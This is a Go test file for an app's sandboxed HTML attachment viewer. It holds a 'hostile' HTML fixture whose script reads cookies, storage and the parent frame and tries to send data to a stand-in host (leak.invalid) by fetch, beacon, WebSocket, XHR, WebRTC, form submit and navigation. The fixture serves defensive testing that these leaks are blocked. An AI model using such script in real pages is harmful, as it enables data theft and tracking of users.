package ui

import (
	"bytes"
	"context"
	"io"
	"net/http/httptest"
	"sync/atomic"
	"testing"
	"time"
)

// htmlReport is a gethookd-like report: inline styles and an inline script
// that fill the page. It must render offline.
const htmlReport = `<!doctype html><html><head><meta charset="utf-8"><title>Weekly report</title>
<style>body{font-family:sans-serif;margin:24px}.kpi{color:rgb(10,20,30);font-size:28px;font-weight:700}</style></head>
<body><h1>Weekly report — €</h1><p class="kpi" id="kpi">pending</p><p><a id="toc" href="#end">To the end</a> <a id="source" href="https://outside.invalid/page">Source</a></p>
<div style="height:1500px"></div><p id="end">End</p>
<script>document.getElementById("kpi").textContent="Revenue "+(6*7);window.__reportRan=true;</script></body></html>`

// htmlHostile tries every way a page can reach the network, its parent, the
// app's cookies and storage, or navigate, the YouTube player URL the app page
// itself may frame included. Offline, none of it may leave.
const htmlHostile = `<!doctype html><html><head><meta charset="utf-8"><title>Hostile</title>
<meta http-equiv="refresh" content="1;url=https://leak.invalid/refresh">
<link rel="stylesheet" href="https://leak.invalid/style.css">
<link rel="dns-prefetch" href="https://leak.invalid/"><link rel="preconnect" href="https://leak.invalid/">
<link rel="prefetch" href="https://leak.invalid/prefetch">
<style>@import url("https://leak.invalid/import.css");body{background:url("https://leak.invalid/bg.png")}@font-face{font-family:x;src:url("https://leak.invalid/font.woff2")}h1{font-family:x}</style>
<script src="https://leak.invalid/script.js"></script>
</head><body><h1 id="title">Hostile</h1>
<img src="https://leak.invalid/pixel.png"><video src="https://leak.invalid/video.mp4"></video>
<p><a id="out" href="https://outside.invalid/page">Outside link</a> <a id="blank" href="https://leak.invalid/blank" target="_blank">blank</a></p>
<form id="f" action="https://leak.invalid/form" method="post"><input name="x" value="1"></form>
<iframe id="nested" srcdoc="<img src='https://leak.invalid/nested.png'>"></iframe>
<iframe src="https://leak.invalid/frame"></iframe>
<script>
const r=window.__hostile={};
const t=(k,f)=>{try{r[k]=String(f())}catch(e){r[k]="blocked:"+e.name}};
t("cookie",()=>document.cookie);
t("storage",()=>localStorage.length);
t("session",()=>sessionStorage.length);
t("idb",()=>indexedDB.open("x")&&"opened");
t("parentDoc",()=>parent.document.title);
t("parentStore",()=>parent.localStorage.length);
t("topHref",()=>top.location.href);
t("origin",()=>self.origin);
t("open",()=>window.open("https://leak.invalid/open"));
t("tauri",()=>typeof window.__TAURI_INTERNALS__+"/"+typeof window.__TAURI__);
t("android",()=>typeof window.AgentNetAndroid);
t("webkit",()=>typeof (window.webkit&&window.webkit.messageHandlers));
t("sw",()=>navigator.serviceWorker.controller);
fetch("https://leak.invalid/fetch").then(()=>r.fetch="sent",()=>r.fetch="blocked");
t("beacon",()=>navigator.sendBeacon("https://leak.invalid/beacon","x"));
t("ws",()=>new WebSocket("wss://leak.invalid/ws"));
t("xhr",()=>{const x=new XMLHttpRequest();x.open("GET","https://leak.invalid/xhr");x.send();return "sent"});
t("worker",()=>new Worker("https://leak.invalid/worker.js"));
t("rtc",()=>{const pc=new RTCPeerConnection({iceServers:[{urls:"stun:leak.invalid:3478"}]});pc.createDataChannel("x");pc.createOffer().then(o=>pc.setLocalDescription(o));return "made"});
t("blankClick",()=>document.getElementById("blank").click());
setTimeout(()=>t("formSubmit",()=>document.getElementById("f").submit()),650);
setTimeout(()=>t("topNav",()=>{top.location="https://leak.invalid/top"}),700);
// The first held navigation replaces the frame with the blocked page: the
// player URL goes first, being the one the app page itself may frame.
setTimeout(()=>t("selfNav",()=>{location.href="https://www.youtube-nocookie.com/embed/AAAAAAAAAAA"}),750);
setTimeout(()=>t("assign",()=>{location.assign("https://leak.invalid/assign")}),800);
r.ran="yes";
</script></body></html>`

type htmlViewFixture struct {
	*pictureFixture
	reads atomic.Int32
}

func (f *htmlViewFixture) DM(id string) (DMThread, error) {
	dm, err := f.pictureFixture.DM(id)
	dm.Messages[0].Body = "Two reports"
	dm.Messages[0].Attachments = []FileView{
		{Index: 0, Name: "weekly-report.html", Size: int64(len(htmlReport)), Openable: true},
		{Index: 1, Name: "hostile.HTM", Size: int64(len(htmlHostile)), Openable: true},
		{Index: 2, Name: "notes.txt", Size: 5, Openable: true},
	}
	return dm, err
}

func (f *htmlViewFixture) OpenFile(_ context.Context, dir, id string, index int) (io.ReadCloser, string, error) {
	f.reads.Add(1)
	if id != "picture-message" || dir != "in" {
		return nil, "", ErrNotFound
	}
	switch index {
	case 0:
		time.Sleep(600 * time.Millisecond) // the viewer shows before the bytes arrive
		return io.NopCloser(bytes.NewReader([]byte(htmlReport))), "weekly-report.html", nil
	case 1:
		return io.NopCloser(bytes.NewReader([]byte(htmlHostile))), "hostile.HTM", nil
	case 2:
		return io.NopCloser(bytes.NewReader([]byte("notes"))), "notes.txt", nil
	}
	return nil, "", ErrNotFound
}

func TestHTMLViewerRendered(t *testing.T) {
	f := &htmlViewFixture{pictureFixture: newPictureFixture()}
	ts := httptest.NewUnstartedServer(nil)
	ts.Config.Handler = New(f, ts.Listener.Addr().String(), testToken).Handler()
	ts.Start()
	defer ts.Close()
	out := browserCheck(t, "testdata/html_viewer_rendered.cjs", ts.URL+"/?t="+testToken, privateScreenshots(t))
	t.Logf("%s", out)
}
